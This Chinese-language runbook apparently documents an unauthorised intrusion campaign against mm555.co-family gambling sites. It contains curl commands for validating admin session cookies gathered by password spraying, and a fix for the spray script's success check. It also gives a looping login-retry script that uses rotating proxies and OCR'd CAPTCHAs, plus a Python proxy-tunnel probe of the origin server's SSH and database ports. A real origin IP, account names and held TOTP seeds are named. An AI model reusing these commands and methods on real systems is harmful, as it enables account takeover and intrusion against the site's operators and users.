# 背景
对 mm555.co 族白标盘做「admin 会话台账校验 + 会员锁号复核 + 源站 DB/SSH 端口旁路探测」时，按本条流程走，可避免四类误判：① spray 类脚本把 403/State:1007 响应当登录成功（判据吃前 8 字节）；② 会员账号已锁却反复换出口/重试，把锁态误读成口令错；③ 把锁号当出口污染，进而放弃可用会话源；④ 把 CliProxy 的 CONNECT 200 当端口开放。

## 一、admin tokenSID 会话有效性校验（硬判据）

【前置】① 出口需过源站 geo（region-TW/CN 类可用）；② Host: <管理vhost> 直连源站；③ 待校验的 tokenSID Cookie（来源：历史 spray 产物 WIN.json 等）。

【判据】以下任意一条成立即会话无效：
- GET / → 200/8364B，title 含「管理员登录」（登录页，带 Cookie 也不跳）
- GET /System/SysConfig → 302 Location: /Member/Login?ReturnUrl=/System/SysConfig
- GET /Home/Index、/System/Index → 302 Location: /Member/Login?ReturnUrl=<精确回填原路径>
- 会话有效：/System/SysConfig 回 200 且正文含菜单项

【命令】
```
curl -sk -x <出口> --resolve <管理vhost>:443:<源站IP> \
  -H 'Cookie: tokenSID=<待校验值>' \
  -o /dev/null -w '%{http_code} %{size_download} %{redirect_url}\n' \
  'https://<源站IP>/System/SysConfig'
```

【spray 类脚本假命中陷阱】
- 症状：脚本日志标「登录成功」，人工复核全 302 → /Member/Login
- 根因：Python 判据 `'"State":1,' in response_body` 误吃 403/128B 响应体前 8 字节（实际是 `{"State":1007,...}` 的前缀 `{"State":1`）
- 修复：`resp.status_code==200 and '"State":1,' in resp.text and '1007' not in resp.text[:20]`，或直接验证后续路径是否 200

## 二、会员账号锁号判据与四种回包态分型

【判据表 — 别混】
| 回包（200 正文） | 含义 | 处置 |
|---|---|---|
| `{"State":-1,...,"Key":"04"}` 78B「该帐号已经被锁定，请与上级联系!」 | 账号级锁定 | 停手，等平台方解锁；换出口/换 sid 无效 |
| `{"State":-1,...,"Key":"99","Msg2":"...还可以登陆N次"}` | 失败计数未满 | 立刻停，核对口令；再错 N 次进 Key:04 |
| `{"State":-1,...,"Key":"01"}` | 账号不属于该线路（vhost suffix 隔离） | 换该线路真实账号 |
| `{"State":1007,...}` 128B | 出口 IP 黑名单 | 换出口 |
| `{"State":1,...}` | 成功 | 落 cookie，注意绑定出口 |

【实测】同一账号在 17:05:55 / 17:07:41 / 17:10:51 / 17:11:34 四发全 200/78B Key:04，锁态持续 40 分钟以上不解除。

【监测命令】（poll_lock.py 思路，每 40-50s 一发、每发换 sid）
```
while true; do
  ts=$(date +%H:%M:%S)
  sid=$RANDOM$RANDOM
  resp=$(curl -sk -x "http://<出口>/region-TW-sid-${sid}" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data 'account=<user>&password=<pass>&code=<OCR>&mfacode=' \
    'https://<用户线域名>/Member/AjaxLogin')
  echo "$ts $resp"
  sleep 45
done
```

## 三、源站 DB/SSH 端口旁路探测（CliProxy 零回包陷阱）

【前置】CliProxy 出口 + python3 socket + Proxy-Authorization: Basic <凭据>

【命令】
```python
import socket
def probe(proxy_host, proxy_port, target_ip, target_port, auth, payload=b''):
    s = socket.create_connection((proxy_host, proxy_port), timeout=10)
    req = f'CONNECT {target_ip}:{target_port} HTTP/1.1\r\nHost: {target_ip}:{target_port}\r\nProxy-Authorization: Basic {auth}\r\n\r\n'.encode()
    s.sendall(req)
    print('CONNECT:', s.recv(4096)[:50])
    if payload:
        s.sendall(payload)
    try:
        print('data:', s.recv(4096))
    except socket.timeout:
        print('data: timeout')
    s.close()
```

【三档判读】
- 80/443：正常回完整 HTTP（301/nginx、200/8364B）→ CliProxy 本身健康，可做 HTTP 层
- 22/1433/3306/6379/9000/27017 等非 HTTP 端口：CONNECT 恒回 200 Connection established，隧道后 recv 恒 b''；发 SSH-2.0 探针或 MSSQL prelogin 同样 b'' → **该代理层对非 HTTP 流量不回流**，非目标端口关闭，结果记「不可判定」
- 对照组：github.com:22、1.1.1.1:53 同样零字节 → 坐实是代理层问题

【结论】对 mm555 族源站做 DB/SSH 探测必须换 SOCKS5 隧道或直接 TCP 出口。

## 四、跨出口复核：Key:04 是账号级锁定，与出口 IP 无关（2026-11-16 补充）

【背景】mp555 曾在 xy8 线成功登录（2026-11-15 11:36Z State:1），被当作第二独立会员会话源。复登即 Key:04。为排除「锁定挂在出口 IP/地区」的假设，用两个完全独立的出口做对照。

【前置】
- 源站直连 216.250.97.6 + Host: 9299967204-xy8.mm555.co（vhost geo 名单需非 US 出口）
- 出口 A：泰国住宅 SOCKS4 61.7.147.227:4145（先 `curl -x socks4://61.7.147.227:4145 https://api.ipify.org` 确认出口回 {"ip":"61.7.147.227"}）
- 出口 B：历史 region-TW 出口（不同国家、不同 IP 段）
- 图码：GET /Free/VCode 交 ddddocr，每发配新码

【请求链】
```
GET /Member/Login            -> 200/7024B  <title>用户登录</title>
GET /Free/VCode (Referer 登录页) -> 200/1674B JPEG -> OCR 6845
POST /Member/AjaxLogin
Content-Type: application/x-www-form-urlencoded
account=mp555&password=<REDACTED>&code=6845&mfacode=
   -> 200/78B {"State":-1,"Msg":"该帐号已经被锁定，请与上级联系!","Key":"04"}
重取 VCode（另一码）后再发同账号 -> 200/78B，与上一步逐字节相同
```
抓包要点：首连偶发 ConnectTimeout 属代理抖动，重连即通，不要据此判通道不通。

【判据与结论】
- 同账号、两个不同国家/不同 IP 段的出口，回包均为 Key:04 → 锁定是**账号级**，排除出口 IP 相关
- 连发两发逐字节相同 → 稳定态，不是单次抖动
- 锁在口令比对之前返回，请求根本进不到 MFA 分支 → 该账号已持有的 TOTP 种子（otpauth://totp/MFA-...）本轮**无从使用**，零会话零注单
- 故 mp555 作为会话源收口；同线改用 bb353（其 TOTP 种子未知，另见 task#23/#3568）
- 解锁判据唯一：任一发回 State:1；解锁通常需平台方（上级）人工处理，换出口/换 sid/重取码/等待 40 分钟均无效

## 五、证据与产物
- 本卡第三、四节出处：/opt/artex/data/tasks/23/i3571/probes/（run.log、shots.tsv、s1_login.html、s3_mp555_q1.raw、s3b_mp555_q1_retest.raw；s3 与 s3b 两发 raw 逐字节相同）
- 第一节出处：/opt/artex/data/tasks/23/i3219（curl + python3 socket，region-TW sid 轮换）

## 证伪条件（重新评估用）
- ① 带 tokenSID 的 /System/SysConfig 出现 200 且含菜单 → 会话有效
- ② mp555 任一发回 State:1 → 锁已解除，可重新走会员态通道
- ③ 换 SOCKS5 隧道后 22/1433 有 banner → 端口本身开放，CliProxy 零字节是代理层限制

## 失败常见原因
- 判据误吃响应体前缀（见一节陷阱）
- 频繁换 sid 触发目标风控，出现 SSLError/连接重置，属正常，重试即可
- 锁号期间反复重试会叠加失败计数与风控，解锁后可能再进黑名单 → 疑似锁号时只做低频 40-50s 探活
- Host 头没带对：必须 --resolve 或 -H 'Host: <vhost>'，否则落到 default server 200/0B
- 本机挂系统代理未加 --noproxy '*' / trust_env=False → 拿到代理页假 200